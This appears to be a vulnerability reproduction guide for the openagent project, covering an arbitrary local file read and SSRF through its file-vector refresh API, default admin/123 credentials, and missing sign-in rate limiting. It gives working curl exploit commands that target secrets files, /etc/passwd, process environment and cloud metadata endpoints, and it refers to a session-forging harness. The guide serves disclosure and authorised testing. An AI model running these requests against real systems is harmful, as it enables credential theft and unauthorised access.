# REPRODUCE.md — openagent findings

Target: `the-open-agent/openagent` @ `4537a5a791fb25cb33197786bb0ab71d8dda275d`
Backend listens on port **14000** (`conf/app.conf` → `httpport`). Run only against instances you own or are authorised to test.

## Prerequisites

- Go toolchain (for the object-layer test) or a running openagent instance
- For OA-RAG-01 live repro: a signed-in **store-admin** session (Casdoor user type `chat-admin`, or user tag `教师`/`家长`), and a store with a configured embedding + model provider (default `store-built-in` in a standard install)
- For OA-AUTH-01 live repro: a fresh instance with local password sign-in enabled (no Casdoor issuer configured — the default)

## Fastest path — one-command E2E (verified 2026-12-22)

```bash
./pocs/e2e_reproduce.sh [path-to-openagent-checkout]   # default ~/Repos/openagent
```

The script builds the backend, starts a fresh SQLite instance on :14000 plus a
mock embeddings/SSRF endpoint on an auto-selected free port, then runs 8
stages / 15 assertions: `admin`/`123` remote signin → unauthenticated negative
control → add providers → local-file read and SSRF exfiltrated through
`/api/get-global-vectors` → vector delete+insert integrity check → forged
**store-admin** session (`chat-admin`, `IsAdmin=false`; confirmed denied on
global-only endpoints) exploits the bug → forged **regular-user** session is
denied. Session forging (`pocs/forge_storeadmin_session.go`) writes a Beego
file-provider session simulating what Casdoor SSO issues — lab harness only.
Prints `PASS`/`FAIL` per check, exits non-zero on failure; logs kept in the
work dir. Requires Go, python3, curl; localhost only. Verified 2026-12-22:
`ALL 15 CHECKS PASSED`.

## OA-RAG-01 — arbitrary local file read via refresh-file-vectors (manual)

Against an already-running instance:

```bash
# 1. Sign in (store-admin, or admin for the mechanics proof) and save cookies:
curl -c cookies.txt -X POST http://127.0.0.1:14000/api/signin \
  -H 'Content-Type: application/json' \
  -d '{"username":"<store-admin>","password":"<password>"}'

# 2. Point the "file URL" at a local path. file.Url is trusted verbatim.
curl -b cookies.txt -X POST http://127.0.0.1:14000/api/refresh-file-vectors \
  -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"probe.md","url":"conf/app.conf"}'
# Expected: {"status":"ok","msg":"","data":true,...} — existing vectors for
# probe.md are deleted, file text is parsed and embedded.

# 3. Read the exfiltrated text:
curl -b cookies.txt http://127.0.0.1:14000/api/get-global-vectors
# The Vector row for file=probe.md contains the parsed contents of conf/app.conf
# (including the shipped MySQL DSN credentials).
```

Other `url` values to try: `/etc/passwd`, `/proc/self/environ`, absolute paths, or `http://169.254.169.254/...` / `http://127.0.0.1:6379/`-style internal URLs for SSRF (response text lands in the vector row — note binary endpoints may fail document parsing; text/html endpoints work best).

Object-layer proof (no HTTP server needed):

```bash
cd /path/to/openagent   # at commit 4537a5a
cp pocs/refresh_file_vectors_test.go object/refresh_file_vectors_poc_test.go

# The three stale upstream test files break compilation at this commit; replace
# each with a one-line stub via a Go build overlay (mapping to /dev/null does
# NOT work — an empty file is a compile error):
printf 'package object\n' > /tmp/empty_pkg_test.go
cat > /tmp/oa-overlay.json <<'JSON'
{"Replace":{
  "/path/to/openagent/object/org_test.go":"/tmp/empty_pkg_test.go",
  "/path/to/openagent/object/name_test.go":"/tmp/empty_pkg_test.go",
  "/path/to/openagent/object/video_import_test.go":"/tmp/empty_pkg_test.go"
}}
JSON

go test -vet=off -overlay=/tmp/oa-overlay.json ./object \
  -run TestRefreshFileVectorsLocalFileRead -v
rm object/refresh_file_vectors_poc_test.go
```

Expected output includes `LOCAL_FILE_SECRET_12345` and `--- PASS`.

## OA-AUTH-01 — default admin credentials

```bash
# Fresh instance, local signin enabled (default, no Casdoor issuer):
curl -X POST http://127.0.0.1:14000/api/signin \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123"}'
# Expected: success response with session claims — admin created by InitUsers()
# with password "123" (object/user.go:235-256).
```

## OA-AUTH-02 — no rate limiting

Repeat the signin POST in a loop; observe no 429/lockout/captcha. `grep -rn "attempt\|lockout\|captcha\|throttle" controllers/ object/` returns no auth-path controls (see `evidence/captures/oa-no-ratelimit-grep.txt`).
